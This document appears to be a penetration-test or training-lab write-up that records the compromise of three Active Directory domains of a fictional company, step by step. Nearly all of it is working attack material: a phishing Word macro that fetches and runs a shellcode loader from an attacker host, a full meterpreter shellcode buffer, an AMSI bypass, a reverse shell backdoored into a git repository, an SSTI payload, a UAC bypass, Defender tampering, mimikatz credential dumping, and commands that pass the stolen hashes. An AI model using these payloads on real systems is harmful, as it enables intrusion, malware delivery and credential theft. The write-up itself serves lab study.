# Network_1

## Scope

Domain 1:
- 192.168.a.200 (WEB04) $!
- 172.16.b.100 (DC01) !
- 172.16.b.60 (CLIENT01) !
- 172.16.b.62 (CLIENT05) $!
- 172.16.x.210 (FILE02) !
- 172.16.b.211 (WEB02) $
- 172.16.b.212 (DEV01)

Domain 2:
- 192.168.a.201 (WEB03)
- 172.16.b.101 (DC02)
- 172.16.b.50 (CLIENT02) $!
- 172.16.b.52 (CLIENT03) !
- 172.16.b.221 (WEB01) !
- 172.16.b.222 (DEV02) $!
- 172.16.b.223 (DB01) !
- 172.16.b.224 (DEV03) !

Domain 3:
- 172.16.b.102 (DC03) !
- 172.16.b.54 (CLIENT07) !
- 172.16.b.225 (DB02) !
- 10.10.c.10 (VAULT01) !


## Enumeration

Ran a nmap/rust scan on the two publicly accessible hosts (WEB03 and WEB04). Both are running a Windows IIS webserver with a company web page displaying on WEB03 port 80. The company email jobs@testcom-int.com is listed as a place to send job applications (which specifically requests word documents). WEB03 is also running a smtp mail server on port 25. Ran `nmap -A` on both hosts which revealed WEB04 is part of the testcom.com domain. 

## Initial Foothold

Phishing through a word doc attached to a job application email was the most obvious attack vector. Initially tried a more advanced word macro with a xor encoded payload embedded. This worked on a test machine but no callback was received when sending to the jab application email. What ended up working was embedding a simple base64 encoded PS cradle in a word macro to download and run a sliver stager payload:

1. Generate a 32-bit powershell formatted payload with msfvenom (from previous experience, 64-bit payloads generally have problems with VBA execution in word macros):
```
msfvenom --platform windows --arch x86 --format ps1 --payload windows/meterpreter/reverse_tcp LHOST=192.168.x.x LPORT=8444 EXITFUNC=thread
```

2. Embed payload in a PS shellcode loader (and serve on a http server):
```
function resolveFunc {

Param ($targetDLL, $targetFunc)

$asm = ([AppDomain]::CurrentDomain.GetAssemblies() | Where-Object { $_.GlobalAssemblyCache -And $_.Location.Split('\\')[-1].Equals('System.dll') }).GetType('Microsoft.Win32.UnsafeNativeMethods')

$tmp=@()

$asm.GetMethods() | ForEach-Object {If($_.Name -eq "GetProcAddress") {$tmp+=$_}}

return $tmp[0].Invoke($null, @(($asm.GetMethod('GetModuleHandle')).Invoke($null, @($targetDLL)), $targetFunc))

}

function getDelType {

Param (

[Parameter(Position = 0, Mandatory = $True)] [Type[]] $func,

[Parameter(Position = 1)] [Type] $delType = [Void]

)

$type = [AppDomain]::CurrentDomain.DefineDynamicAssembly((New-Object System.Reflection.AssemblyName('ReflectedDelegate')), [System.Reflection.Emit.AssemblyBuilderAccess]::Run).DefineDynamicModule('InMemoryModule', $false).DefineType('MyDelegateType', 'Class, Public, Sealed, AnsiClass, AutoClass',[System.MulticastDelegate])

$type.DefineConstructor('RTSpecialName, HideBySig, Public', [System.Reflection.CallingConventions]::Standard, $func).SetImplementationFlags('Runtime, Managed')

$type.DefineMethod('Invoke', 'Public, HideBySig, NewSlot, Virtual', $delType, $func).SetImplementationFlags('Runtime, Managed')

return $type.CreateType()

}

$memSetup = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer((resolveFunc kernel32.dll VirtualAlloc), (getDelType @([IntPtr], [UInt32], [UInt32], [UInt32]) ([IntPtr]))).Invoke([IntPtr]::Zero, 0x1000, 0x3000, 0x40)

[Byte[]] $buf = 0xfc,0xe8,0x8f,0x0,0x0,0x0,0x60,0x89,0xe5,0x31,0xd2,0x64,0x8b,0x52,0x30,0x8b,0x52,0xc,0x8b,0x52,0x14,0x31,0xff,0x8b,0x72,0x28,0xf,0xb7,0x4a,0x26,0x31,0xc0,0xac,0x3c,0x61,0x7c,0x2,0x2c,0x20,0xc1,0xcf,0xd,0x1,0xc7,0x49,0x75,0xef,0x52,0x57,0x8b,0x52,0x10,0x8b,0x42,0x3c,0x1,0xd0,0x8b,0x40,0x78,0x85,0xc0,0x74,0x4c,0x1,0xd0,0x50,0x8b,0x58,0x20,0x8b,0x48,0x18,0x1,0xd3,0x85,0xc9,0x74,0x3c,0x31,0xff,0x49,0x8b,0x34,0x8b,0x1,0xd6,0x31,0xc0,0xc1,0xcf,0xd,0xac,0x1,0xc7,0x38,0xe0,0x75,0xf4,0x3,0x7d,0xf8,0x3b,0x7d,0x24,0x75,0xe0,0x58,0x8b,0x58,0x24,0x1,0xd3,0x66,0x8b,0xc,0x4b,0x8b,0x58,0x1c,0x1,0xd3,0x8b,0x4,0x8b,0x1,0xd0,0x89,0x44,0x24,0x24,0x5b,0x5b,0x61,0x59,0x5a,0x51,0xff,0xe0,0x58,0x5f,0x5a,0x8b,0x12,0xe9,0x80,0xff,0xff,0xff,0x5d,0x68,0x33,0x32,0x0,0x0,0x68,0x77,0x73,0x32,0x5f,0x54,0x68,0x4c,0x77,0x26,0x7,0x89,0xe8,0xff,0xd0,0xb8,0x90,0x1,0x0,0x0,0x29,0xc4,0x54,0x50,0x68,0x29,0x80,0x6b,0x0,0xff,0xd5,0x6a,0xa,0x68,0xc0,0xa8,0x2d,0xd8,0x68,0x2,0x0,0x20,0xfb,0x89,0xe6,0x50,0x50,0x50,0x50,0x40,0x50,0x40,0x50,0x68,0xea,0xf,0xdf,0xe0,0xff,0xd5,0x97,0x6a,0x10,0x56,0x57,0x68,0x99,0xa5,0x74,0x61,0xff,0xd5,0x85,0xc0,0x74,0xa,0xff,0x4e,0x8,0x75,0xec,0xe8,0x67,0x0,0x0,0x0,0x6a,0x0,0x6a,0x4,0x56,0x57,0x68,0x2,0xd9,0xc8,0x5f,0xff,0xd5,0x83,0xf8,0x0,0x7e,0x36,0x8b,0x36,0x6a,0x40,0x68,0x0,0x10,0x0,0x0,0x56,0x6a,0x0,0x68,0x58,0xa4,0x53,0xe5,0xff,0xd5,0x93,0x53,0x6a,0x0,0x56,0x53,0x57,0x68,0x2,0xd9,0xc8,0x5f,0xff,0xd5,0x83,0xf8,0x0,0x7d,0x28,0x58,0x68,0x0,0x40,0x0,0x0,0x6a,0x0,0x50,0x68,0xb,0x2f,0xf,0x30,0xff,0xd5,0x57,0x68,0x75,0x6e,0x4d,0x61,0xff,0xd5,0x5e,0x5e,0xff,0xc,0x24,0xf,0x85,0x70,0xff,0xff,0xff,0xe9,0x9b,0xff,0xff,0xff,0x1,0xc3,0x29,0xc6,0x75,0xc1,0xc3,0xbb,0xe0,0x1d,0x2a,0xa,0x68,0xa6,0x95,0xbd,0x9d,0xff,0xd5,0x3c,0x6,0x7c,0xa,0x80,0xfb,0xe0,0x75,0x5,0xbb,0x47,0x13,0x72,0x6f,0x6a,0x0,0x53,0xff,0xd5

[System.Runtime.InteropServices.Marshal]::Copy($buf, 0, $memSetup, $buf.length)

$threadSetup =

[System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer((resolveFunc kernel32.dll CreateThread), (getDelType @([IntPtr], [UInt32], [IntPtr], [IntPtr],[UInt32], [IntPtr]) ([IntPtr]))).Invoke([IntPtr]::Zero,0,$memSetup,[IntPtr]::Zero,0,[IntPtr]::Zero)

[System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer((resolveFunc kernel32.dll WaitForSingleObject), (getDelType @([IntPtr], [Int32]) ([Int]))).Invoke($threadSetup, 0xFFFFFFFF)
```

3. Base64 encode a PS download/run cradle:
```
[Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes("iex((new-object system.net.webclient).downloadstring('http://192.168.x.x/run.txt'))"))
```

4. Embed PS cradle in Word macro VBA code:
```
Sub Populate()
    Dim str As String
    str = "powershell -enc aQBlAHgAKAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQAIABzAHkAcwB0AGUAbQAuAG4AZQB0AC4AdwBlAGIAYwBsAGkAZQBuAHQAKQAuAGQAbwB3AG4AbABvAGEAZABzAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADkAMgAuADEANgA4AC4ANAA1AC4AMgAxADYALwByAHUAbgAuAHQAeAB0ACcAKQApAA=="
    Shell str, vbHide
End Sub

Sub Document_Open()
    Populate
End Sub

Sub AutoOpen()
    Populate
End Sub
```

5. Create a mock job application as a macro-enable Word document and save the macro to the document.

6. Generate 32-bit Sliver stager listener profile (works with the msfvenom payload previously generated):
```
profiles new --mtls 192.168.x.x --format shellcode --arch x86 win32-testcom
```

7. Run Sliver C2 listeners:
```
mtls
stage-listener --url tcp://192.168.x.x:8444 --profile win32-testcom
```

![](img/sliver.png)

8. Send email to WEB03 with Word doc attached:
```
sendEmail -s 192.168.x.201 -t jobs@testcom-int.com -f phisherman@testcom-int.com -u "JOB APPLICATION" -m "I <3 employment." -a ./jobApp3.docm
```
(used a random email with the same domain but that worked fine)

After a few moment a callback is received on the sliver listener as the user "sam.fisher" on CLIENT02 (.50).


## Further Compromise

On CLIENT02, ran local enumeration script and sharphound (`sharp-hound-4 -- '-c all -s'`) through sliver session. WinPEAS showed that the AlwaysInstallElevated registry variables were enabled, which means that we can execute msi installers in an administrator context. Initially tried to generate a reverse shell msi payload through msfvenom with `msfvenom --payload windows/x64/meterpreter/reverse_tcp --format msi LHOST=192.168.x.x LPORT=8443 -o setup.msi` as well as adding a user to the local administrator group with `msfvenom --payload windows/exec CMD='net user test P@ssword12345 /add && net localgroup administrators test /add' --format msi -o setup.msi`, but neither worked. Ended up having to use a separate exe-msi wrapper application to msi-ify a Sliver C2 beacon, upload to CLIENT02, and run with `msiexec /quiet /i driver.msi`. This gave a callback with a system shell.

Dumping cached hashes and tickets with mimikatz using `sekurlsa::logonpasswords` and `sekurlsa::tickets` had errors for some reason, but got the local admin hash with `lsadump::sam`

Set up a tunnel for accessing the internal 172.16.x.x network:

On kali: 
```
./chisel server --port 8050 --reverse
```

On CLIENT02:
```
.\chisel.exe client 192.168.x.x:8050 R:9050:socks
```

From bloodhound, it looks like the machines accessible from here domain-wise (testcom-INT) are CLIENT03, DEV02, DEV03, WEB01, DB01, and DC02.

Checked the admin hash from CLIENT02 on CLIENT03 which showed we can use the hash to access both machines:
```
proxychains nxc smb 172.16.x.52 -u 'CLIENT03\Administrator' -H ed24fcb9e3b90bf35eab10161b31c0de
```

Was able to use both smbexec and psexec to get a system shell.
```
proxychains impacket-smbexec -hashes 00000000000000000000000000000000:ed24fcb9e3b90bf35eab10161b31c0de 'Administrator'@172.16.x.52
proxychains impacket-psexec -hashes 00000000000000000000000000000000:ed24fcb9e3b90bf35eab10161b31c0de 'Administrator'@172.16.x.52
```

On CLIENT03, some command executions were denied, but was able to bypass by uploading an AMSI bypass reverse shell csproj file and executing with msbuild:

1. Run listener on kali (along with http server):
```
rlwrap nc -nvlp 8081
```

2. Base64 encode PS download command:
```
[Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes("(new-object system.net.webclient).downloadfile('http://192.168.x.x/bypass.csproj', 'c:\\windows\\tasks\\lol.csproj')"))
```

3. Run encoded command in psexec shell, then run the downloaded csproj file using msbuild:
```
powershell -enc <base64 payload string>
powershell -c "C:\Windows\Microsoft.NET\Framework64\v4.0.30319\msbuild.exe .\lol.csproj"
```
(The prompt for entering the callback ip and port given by the bypass csproj are not visible due to the limited psexec shell, but entering them one after another gave a callback)

From the unconstrained reverse shell, ran another encoded powershell command to download and run a PS shellcode loader similar to the the one used with the original Word macro. This gave a callback to the Sliver C2 server with a system shell.

Dumped hashes/tickets and found the hash for a domain user "michelle.baker" who has a session on this machine. Bloodhound shows she is a member of the DEV group in testcom-INT. in her home directory there is a ssh key pair for a login as dev@dev02. Downloading the key locally and authenticating through the proxy there is a password prompt. Was able to crack locally with:
```
ssh2john mbaker > mbaker.hash
john --wordlist=/usr/share/wordlists/rockyou.txt mbaker.hash
```

Then ssh into DEV02 (.222) with `proxychains ssh -i mbaker dev@172.16.x.222` and password `Password1`. An administrator and ansible user exist with ssh folders but permissions restrict access to both. In the dev home directory, however, there is a file called ".root.enc" which is an ansible vault secret. Downloaded locally and, formatted (starts with $ANSIBLE_VAULT, remove leading whitespace), and cracked with:
```
ansible2john ansible_vault > ansible_vault.hash
john --wordlist=/usr/share/wordlists/rockyou.txt ansible_vault.hash
```

Then using the cracked password, viewed the secret with: `ansible-vault view ./ansible_vault`. Was able to ssh back in to .222 as root with this password (f5wQgVqkrT6q). As root, copied the ansible user private ssh key (administrator user had no keys in .ssh). With the ansible ssh key, was able to get an ssh session on DEV03 (.224) using:
```
proxychains ssh -i ansible_id ansible@172.16.x.224
```

 The bash history for the ansible user shows the command `sudo -i Srazqa3xRoVL`. Running `sudo -i` with that password elevates the session to a root shell.

Generated linux Sliver beacon for a backup pivot on DEV03 with:
```
generate beacon --mtls 192.168.x.x --os linux --arch amd64 --format elf --save /home/kali/Downloads
```

Though they do not have a local account, the domain user "terence.ford" has ownership some random tmp files that appeared in linpeas script output, which means they likely have some connection to DEV03. Bloodhound shows they have a session and GenericWrite permissions on WEB01 (.221), which would make them a good pivot. Also of interest is the microsoft directory in /opt, which contains a powershell installation. Running `ps aux | grep ssh` shows that terence.ford has a session. Tried to find a way to hijack the ssh session but ran into dead ends. Eventually noticed that in /tmp there is a KRB5CC file . It is renewed regularly, but upon downloading and exporting it locally, the ticket has a 10 hour expiration. A session on WEB01 using the ticket in combination with GenericWrite privs through resource-based constrained delegation as follows (with guidance from bloodhound):

1. Set domains/hostnames/IPs for DCO2 and WEB01 in local /etc/hosts file for correct domain resolution. Example line: `172.16.142.101 DC02.testcom-INT.COM testcom-INT.COM`

2. Export the terence.ford kerberos ccache file locally after exfilfrom DEV03:
```
export KRB5CCNAME=/home/kali/Downloads/krb5cc_1501201132_0aX2xX
```
(Check status with `klist`)

3. Create SPN that we control through creating a fake computer:
```
proxychains impacket-addcomputer -computer-name 'TEST$' -computer-pass 'P@ssword12345' -dc-host dc02.testcom-int.com -dc-ip 172.16.x.101 testcom-INT.COM/terence.ford -k -no-pass
```

4. Set delegation permissions on new "test" computer:
```
proxychains impacket-rbcd -delegate-from 'TEST$' -delegate-to 'WEB01$' -action write -dc-ip 172.16.x.101 testcom-INT.COM/terence.ford -k -no-pass
```

5. Un-export the original kerberos ticket we were using, otherwise the next command gives an error:
```
unset KRB5CCNAME
```

6. Using newly set delegation permissions, request a ticket for the file share service on WEB01:
```
proxychains impacket-getST -spn cifs/WEB01.testcom-INT.COM -dc-ip 172.16.x.101 'testcom-int.com/test$:P@ssword12345' -impersonate Administrator
```

7. Export this new ticket:
```
export KRB5CCNAME=/home/kali/Downloads/Administrator@cifs_WEB01.testcom-INT.COM@testcom-INT.COM.ccache
```

8. Get shell on WEB01 using smbexec:
```
proxychains impacket-smbexec 'testcom-int.com/Administrator@web01.testcom-int.com' -k -no-pass
```
(can use `proxychains impacket-psexec -hashes 00000000000000000000000000000000:49180f0b9f2961607ae90ab246e42413 Administrator@172.16.x.221` to get back in without having kerberos ticket)


From the system smbexec shell, established a Sliver session for more flexibility again through the PS cradle which downloads and runs the shellcode loader that was previously used.
```
powershell -ep bypass -enc aQBlAHgAKAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQAIABzAHkAcwB0AGUAbQAuAG4AZQB0AC4AdwBlAGIAYwBsAGkAZQBuAHQAKQAuAGQAbwB3AG4AbABvAGEAZABzAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADkAMgAuADEANgA4AC4ANAA1AC4AMgAxADYALwByAHUAbgAuAHQAeAB0ACcAKQApAA==
```

From Sliver shell on WEB01, ran another sharphound collection to see if any new info would show up on bloodhound. The last remaining visible machine to be owned in this domain besides DC02 and WEB03 is DB01, which is likely some kind of MSSQL server.

Found a MSSQL link to DB01 through WEB01 with:
```
execute-assembly /home/kali/Downloads/MSSQLand.exe /c:token /h:DB01 /a:whoami
```

To be able to authenticate via MSSQL link to DB01, got the *machine* hash on WEB01 (used a few incorrect ones at first) by clearing any existing Defender AV definitions and dumping with mimikatz through Sliver:
```
execute -o cmd /c "C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
execute -o cmd /c "c:\\windows\\system32\\spool\\drivers\\color\\mimi.exe privilege::debug lsadump::secrets exit"
```

Then used mssql pwner to connect and execute another shellcode loader to establish a sliver session:
```
proxychains mssqlpwner -hashes ':3edb97c53fee76cc7717d9d96d188bb4' 'web01$'@172.16.142.223 -windows-auth interactive
set-link-server DB01
exec "powershell -enc aQBlAHgAKAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQAIABzAHkAcwB0AGUAbQAuAG4AZQB0AC4AdwBlAGIAYwBsAGkAZQBuAHQAKQAuAGQAbwB3AG4AbABvAGEAZABzAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADkAMgAuADEANgA4AC4ANAA1AC4AMgAxADYALwByAHUAbgAuAHQAeAB0ACcAKQApAA=="
```

This gave us a shell as NT Service\MSSQL$SQLEXPRESS, which has the service account seImpersonate privileges. Uploaded a Sliver beacon payload as driver.exe, then used GodPotato to get a SYSTEM shell:
```
.\GodPotato-NET4.exe -cmd "cmd.exe /c c:\\windows\\system32\\spool\\drivers\\color\\driver.exe"
```

MSSQL pwner also showed a link through DB01 to DB02, which resides in a separate domain. Was able to establish another Sliver session by setting the link to DB02 in the MSSQL pwner interactive shell, and then running the same PS shellcode loader as before (though it took significantly longer to run and call back). On DB02, we are now part of the testcom-lab.com domain. Gained admin through GodPotato running another Sliver beacon, then ran another sharphound collection to gather info (again through sliver using `sharp-hound-4 -- '-c all -s'`).  Looking at the MSSQL Pwner enumeration, there is a database called wordpress, which looks like it is used to store credentials and other info for the wordpress instance running on VAULT01 (10.10.x.10). There is only the admin user stored in the database, with a hash of the form `$P$abcd...`. 

**Plan A:**
Tried to crack locally using JTR to auto detect the format but had no luck with a few different wordlists. 

**Plan B:**
Then decided to simply replace the hash with that of a known one for a dummy password, using [this](https://codebeautify.org/wordpress-password-hash-generator) website to generate one. With the new hash, tried to update the database through MSSQL Pwner using multimple variants of this command:
```
UPDATE `wordpress.dbo.wp_users` SET `user_pass` = '$P$Brp2GDyA4NNjMjUrRd4ztoj5qf9bPD1' WHERE `wordpress.dbo.wp_users.user_login` = 'admin'
```
but got a message after every attempt saying it failed and could not figure out why or get it to work. 

**Plan C:**
Enabled RDP on DB02 in order to use the graphical SSMS with the following--

1. Create a new user and add them to the administrator and RDP user groups (through system shell on sliver beacon):
```
net user test P@ssword123 /add
net localgroup "Administrators" test /add
net localgroup "Remote Desktop Users" test /add
```
Was able to RDP in but had trouble with database permissions even after granting additional database permissions so ended up changing the local admin password and using that instead:
```
net user Administrator P@ssword123
net localgroup "Remote Desktop Users" Administrator /add
```

2. Enable RDP:
```
execute -o powershell -c "Set-ItemProperty -Path 'HKLM:\System\CurrentControlSet\Control\Terminal Server' -name fDenyTSConnections -value 0"
```
Verify value has been set to 0 with:
```
execute -o powershell -c "Get-ItemProperty -Path 'HKLM:\System\CurrentControlSet\Control\Terminal Server' -name fDenyTSConnections"
```
Then ran the following (both through Sliver execute and a shell) to permit through firewall but it hung, so not sure if it even ended up taking effect in the end:
```
execute -o powershell -c "Enable-NetFirewallRule -DisplayGroup 'Remote Desktop'"
```

3. RDP in to DB02:
```
proxychains xfreerdp /u:'DB02\Administrator' /p:'P@ssword123' /v:172.16.x.225 /cert-ignore -dynamic-resolution
```

4. Run SSMS and execute the following SQL commands to update the wordpress admin password hash:
```
USE wordpress;
UPDATE [wp_users] SET user_pass = '$P$B0STh9TyO1wfn2CGux0Mk4pAZt42zO0' WHERE user_login = 'admin';
```

With the password changed, we can log in to the admin panel of VAULT01 at http://10.10.x.10/wp-admin using admin/P@ssword123.

From here, uploaded and activated a custom plugin to create a reverse shell (used [this one](https://github.com/4m3rr0r/Reverse-Shell-WordPress-Plugin)) which was caught on a netcat listener and then upgraded to a sliver beacon using the encoded PS shellcode download/runner cradle used prior.


After getting into VAULT01, switched attention to the public facing WEB04, which has a default IIS page when visited by ip address but shows a ASP.NET MVC page when visited by FQDN (added the line `192.168.x.200 WEB04 WEB04.testcom.COM testcom.COM` to /etc/hosts). The page source mentions the server is running ASP.NET Razor. Research on Razor shows a potential server-side template injection (SSTI) vulnerability may exist, which is basically just getting the the Razor parser to execute arbitrary commands by sending code wrapped in a variant of @() or @{} through one of the parameters in the GET request to the server. The server hosts a page where survey answers can be filled in, and after some experimentation with input, the following snippet can be included in one of the input fields to run an encoded powershell command to download and run the shellcode loader as used prior (hosted on an attacker http server):
```
@System.Diagnostics.Process.Start("cmd.exe","/c powershell -enc aQBlAHgAKAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQAIABzAHkAcwB0AGUAbQAuAG4AZQB0AC4AdwBlAGIAYwBsAGkAZQBuAHQAKQAuAGQAbwB3AG4AbABvAGEAZABzAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADkAMgAuADEANgA4AC4ANAA1AC4AMgAxADYALwByAHUAbgAuAHQAeAB0ACcAKQApAA==");
```

![](img/web04_survey.png)

This gave a shell as the "svc_web" user. Nothing looked particularly vulnerable to privilege escalation after running an auto-enumeration script. After running another sharphound collection and importing into bloodhound, the svc_web and svc_file accounts show up as kerberoastable. Ran kerberoast through sliver session with:
```
execute-assembly /home/kali/Downloads/Rubeus.exe kerberoast /outfile:hashes.kerberoast
```

Then copied the hash file locally and was able to crack both passwords with hashcat:
```
hashcat -m 13100 hashes.kerberoast /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule --force
```
(The extra mutation rule was unnecessary since the passwords were simple)

From here, initially tried to use rubeus again to impersonte the admin user on file02 and generate a kerberos ticket. This gave errors but was able to do the same thing locally with impacket:
```
proxychains impacket-getST -spn 'cifs/file02' -impersonate Administrator testcom.com/svc_file:'August25' -dc-ip 172.16.x.100
```

Then clear any existing kerberos ticket, export the new one, and get a shell with psexec:
```
unset KRB5CCNAME
export KRB5CCNAME=Administrator@cifs_file02@testcom.COM.ccache
proxychains impacket-psexec administrator@file02 -k -no-pass
```
(make sure an entry for the FQDN of file02 exists in /etc/hosts)

Got a beacon/session running and dumped system and cached ntlm hashes, for which one existed from the domain user "Diane.Clarke". Ran another sharphound collection. Diane.Clarke shows up as a member of the LAPS readers group. Ran a meterpreter payload to get a session as system, then migrated to a process owned by Diane. With her group membership, used the enum_laps msf module to dump laps passwords for file02 and web04.
```
ps
migrate <Diane.Clarke service PID>
ctr-z -y
use post/windows/gather/credentials/enum_laps
set session 1
run
```

Then psexec in to web04 with administrator password:
```
impacket-psexec Administrator:'i{Ph)k(X77Z)ko'@192.168.x.200
```

Set up a system-level sliver beacon, then cleared AV definitions and dumped cached credentials with mimikatz. The user "sharon.hudson" had a cached ntlm hash. Spraying the hash on some other hosts in the domain shows we have access to CLIENT01 (.60), which we can use to psexec in to the host:
```
proxychains nxc smb 172.16.x.60 -u sharon.hudson -H 7aadaf64224641764d53fb8e79ec74ae
proxychains impacket-psexec -hashes 00000000000000000000000000000000:7aadaf64224641764d53fb8e79ec74ae sharon.hudson@172.16.x.60
```

Established another Sliver beacon and enumerated. Found a ssh key for the user "juan.salazar". Was also able to crack the passphrase using:
```
ssh2john jsalazar > jsalazar.hash
john --wordlist=/usr/share/wordlists/rockyou.txt jsalazar.hash
```

This user is part of the dev group, so tried to ssh into DEV01 (.212). Even with the key and passphrase the user password was still required. Browsing to port 80 on DEV01 with a proxied browser shows a gitlab login page. Fuzzed for additional directories with:
```
proxychains -q feroxbuster -u http://172.16.x.212 -x js,html,php,asp,aspx,txt,pds,json,pdf
```

The /explore directory shows a public repository for a wiki.js application owned by jsalazar. The config.yml shows that it is configured to run on port 3000, and browsing to that port on WEB02 (.211) through a proxied browser shows the project's homepage. The repository can be backdoored to obtain code execution on WEB02 with the following steps:

1. Add the jsalazar key to local ssh-agent and clone the repository:
```
ssh-add ./jsalazar
proxychains git clone git@dev01.testcom.com:jsalazar/monitor.git
```

2. Add code in server/index.js to create a reverse shell:
```
const net = require("net")
const cp = require("child_process")
sh = cp.spawn("cmd", []);
var client = new net.Socket();
client.connect(8090, "192.168.x.x", function(){
        client.pipe(sh.stdin);
        sh.stdout.pipe(client);
        sh.stderr.pipe(client);
});
```

3. Commit and push changes to git repo:
```
git add *
git config user.email "jsalazar@testcom.com"
git config user.name "jsalazar"
git commit -m "bug fix"
proxychains git push
```

5. Run netcat listener:
```
rlwrap nc -nvlp 8090
```

6. Browse to `http://web02.testcom.com:3000/` after changes are pushed.

7. Run PS shellcode loader download command on netcat shell to get Sliver C2 session:
```
powershell.exe -enc aQBlAHgAKAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQAIABzAHkAcwB0AGUAbQAuAG4AZQB0AC4AdwBlAGIAYwBsAGkAZQBuAHQAKQAuAGQAbwB3AG4AbABvAGEAZABzAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADkAMgAuADEANgA4AC4ANAA1AC4AMgAxADYALwByAHUAbgAuAHQAeAB0ACcAKQApAA==
```
(originally tried to execute this command wrapped with `require('child_process').exec()` straight through the javascript code. A download hit showed up on the http server but no callback to the Sliver server was received.)

This gives a session as the user "sally.mason". Ran another bloodhound collection. No particularly juicy vectors for privilege escalation showed up when enumerating locally, but bloodhound shows that sally.mason has permissions to change the password multiple users in the domain (though they all seem to be unprivileged without any interesting group memberships or permissions). One user that sally.mason can change the password for, "martin.smith", has GenericWrite permissions over another seemingly unprivileged user "mary.goldstein". Used the following to change the password for martin.smith:

1. In powershell, bypass AMSI with one-liner:
```
$a=[Ref].Assembly.GetTypes();Foreach($b in $a) {if ($b.Name -like "*iUtils") {$c=$b}};$d=$c.GetFields('NonPublic,Static');Foreach($e in $d) {if ($e.Name -like "*Context") {$f=$e}};$g=$f.GetValue($null);[IntPtr]$ptr=$g;[Int32[]]$buf = @(0);[System.Runtime.InteropServices.Marshal]::Copy($buf, 0, $ptr, 1)
```

2. Import PowerView:
```
Import-Module .\PowerView.ps1
```

3. Change password:
```
$UserPassword = ConvertTo-SecureString 'Password123!' -AsPlainText -Force; Set-DomainUserPassword -Identity martin.smith@testcom.com -AccountPassword $UserPassword; Set-DomainObject -Identity martin.smith@testcom.com -Set @{'pwdLastSet'='0'};
```
(Tried to do all this in memory through Sliver with sharpview and execute-assembly but got errors so resorted to running off disk)


From here, martin.smith' GenericWrite permissions on mary.goldstein can be used to set the scriptPath property that executes when mary.goldstein logs on to a host--

Run a SMB share locally that hosts a Sliver beacon exe:
```
impacket-smbserver DEV_SHARE . -smb2support
```

Then set the scriptPath property for mary.goldstein using bloodyAD and the martin.smith password set prior through the WEB04 proxy tunnel:
```
proxychains bloodyAD --host 'dc01.testcom.com' -d 'testcom.com' -u 'martin.smith' -p 'Password123!' set object 'mary.goldstein' scriptPath -v '\\192.168.x.x\DEV_SHARE\driver.exe'
```

After waiting a few minutes, a callback is received from the CLIENT05 (.62) host as mary.goldstein. Running `whoami /groups` shows this user is a local administrator, but UAC is enabled. Limited privileges shown when running `whoami /priv`. Uploaded a sliver beacon exe and used fodhelper to get a new UAC-bypassed session by running the following in powershell:
```
New-Item -Path HKCU:\Software\Classes\ms-settings\shell\open\command -Value "cmd.exe /c c:\\windows\\system32\\spool\\drivers\\color\\driver.exe" -Force
New-ItemProperty -Path HKCU:\Software\Classes\ms-settings\shell\open\command -Name DelegateExecute -PropertyType String -Force
C:\Windows\System32\fodhelper.exe
```

With the standard admin privileges enabled in this new session, used GodPotato to run the beacon again as SYSTEM. When enumerating the system, a domain admin user, "julia.vennetti" is shown as logged in to this machine. Wiped AV definitions and used mimikatz to dump the cached NTLM hash, then used psexec to log in to DC01 (.100):
```
execute -o cmd /c "C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
execute -o cmd /c "c:\\windows\\system32\\spool\\drivers\\color\\mimi.exe privilege::debug sekurlsa::logonpasswords exit"
```

```
proxychains impacket-psexec -hashes 00000000000000000000000000000000:d7cafc10bdcb3a5de07c0c31be254023 Julia.Vennetti@172.16.x.100
```

Established another Sliver beacon and dumped the testcom.com domain admin hash via dcsync with mimikatz:
```
lsadump::dcsync /user:administrator
```

With the testcom.com domain fully compromised, turned attention back to testcom-lab and testcom-int. Bloodhound shows the domains share trust. Tried to create a golden ticket, but dumping the krbtgt hash for the other domains gave errors. When checking objects with foreign domain group memberships in bloodhound, the user "Robert.Klein" shows up as belonging to testcom.com while also having membership in the cladmins@testcom-lab.com group. Used dcsync to dump the user's hash:
```
lsadump::dcsync /domain:testcom.com /user:robert.klein
```

Then tried to PTH with RDP into the remaining hosts in testcom-lab (CLIENT07 and DC03). When this failed, tried psexec and got a shell on CLIENT07 with:
```
proxychains impacket-psexec -hashes 00000000000000000000000000000000:8fe914c2a09c571ca305f45a2ed7f868 patrick.gibson@172.16.x.54
```

Established sliver beacon with a session as system, then again dumped cached ntlm hashes with mimikatz. The testcom-lab domain admin "Jon.Kramer" had one cached, which can be used to psexec into DC03 and fully compromise testcom-lab.com:
```
proxychains impacket-psexec -hashes 00000000000000000000000000000000:6059a6af25a58df553347bbeb7f35166 Jon.Kramer@172.16.x.102
```



